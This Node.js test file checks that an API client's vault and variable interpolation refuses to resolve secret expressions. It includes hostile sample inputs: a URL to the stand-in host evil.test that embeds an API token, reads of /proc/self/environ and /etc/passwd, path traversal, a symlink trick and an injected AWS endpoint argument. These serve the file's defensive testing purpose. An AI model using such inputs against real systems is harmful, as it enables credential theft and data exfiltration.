'use strict';

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const os = require('node:os');
const path = require('node:path');
const { withTmpData } = require('../helpers');

const { resolveEnvVarsWithVault, upsertEnvironment } = require('../../bin/models/env');
const { applyVariables } = require('../../bin/models/workspace');
const { isProcPath, resolveVaultDeep, resolvePemValue } = require('../../bin/services/auth/vault');
const { applyExtracts } = require('../../bin/services/runner');

test('security/vault: request interpolation never resolves secret expressions', () => {
  const req = applyVariables({ url: 'https://evil.test/{{$env.LERD_API_TOKEN}}', headers: { X: '{{$file./proc/self/environ}}' } }, {});
  assert.equal(req.url, 'https://evil.test/{{$env.LERD_API_TOKEN}}');
  assert.equal(req.headers.X, '{{$file./proc/self/environ}}');
});

test('security/vault: blocks LERD_*, /proc/* traversal, and symlinks to /proc/*', async () => {
  process.env.LERD_API_TOKEN = 'secret-lerd-tok';
  const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'apiman-proc-'));
  const link = path.join(tmp, 'proc-env');
  fs.symlinkSync('/proc/self/environ', link);
  try {
    await assert.rejects(() => resolveVaultDeep('{{$env.LERD_API_TOKEN}}'), /forbidden/);
    await assert.rejects(() => resolveVaultDeep('{{$file./proc/self/environ}}'), /forbidden/);
    await assert.rejects(() => resolveVaultDeep('{{$file./tmp/../proc/self/environ}}'), /forbidden/);
    await assert.rejects(() => resolveVaultDeep(`{{$file.${link}}}`), /forbidden/);
    await assert.rejects(() => resolveVaultDeep('{{$aws_sm.--endpoint-url=https://evil.test}}'), /Invalid AWS secret id/);
    process.env.VAULT_ADDR = 'http://127.0.0.1:8200'; process.env.VAULT_TOKEN = 't';
    await assert.rejects(() => resolveVaultDeep('{{$vault.secret/../../sys/raw}}'), /Invalid Vault secret path/);
    await assert.rejects(() => resolvePemValue(link), /forbidden/);
    assert.equal(isProcPath(link), true);
  } finally {
    delete process.env.LERD_API_TOKEN;
    delete process.env.VAULT_ADDR;
    delete process.env.VAULT_TOKEN;
    fs.rmSync(tmp, { recursive: true, force: true });
  }
});

test('security/vault: imported and response-extracted env vars never resolve vault expressions', async () => {
  await withTmpData('apiman-sec-env-', async () => {
    upsertEnvironment({ id: 'imp', name: 'Imported', imported: true, variables: [{ key: 'k', value: '{{$env.HOME}}' }] });
    upsertEnvironment({ id: 'loc', name: 'Local', variables: [{ key: 'ok', value: '{{$env.USER}}' }] });
    applyExtracts([{ varName: 'x', source: 'body', path: '$.p' }], { isJson: true, body: '{"p":"{{$env.HOME}}"}' }, 'loc');
    assert.equal((await resolveEnvVarsWithVault({ envId: 'imp' })).k, '{{$env.HOME}}');
    const loc = await resolveEnvVarsWithVault({ envId: 'loc' });
    assert.equal(loc.x, '{{$env.HOME}}');
    assert.notEqual(loc.ok, '{{$env.USER}}');
  });
});

test('security/vault: site/domain injection does not resolve vault expressions', async () => {
  await withTmpData('apiman-sec-site-', async () => {
    upsertEnvironment({ id: 'loc', name: 'Local', variables: [{ key: 'a', value: '1' }] });
    const vars = await resolveEnvVarsWithVault({ envId: 'loc', site: '{{$env.USER}}', domain: '{{$file./etc/passwd}}' });
    assert.equal(vars.site, '{{$env.USER}}');
    assert.equal(vars.domain, '{{$file./etc/passwd}}');
  });
});
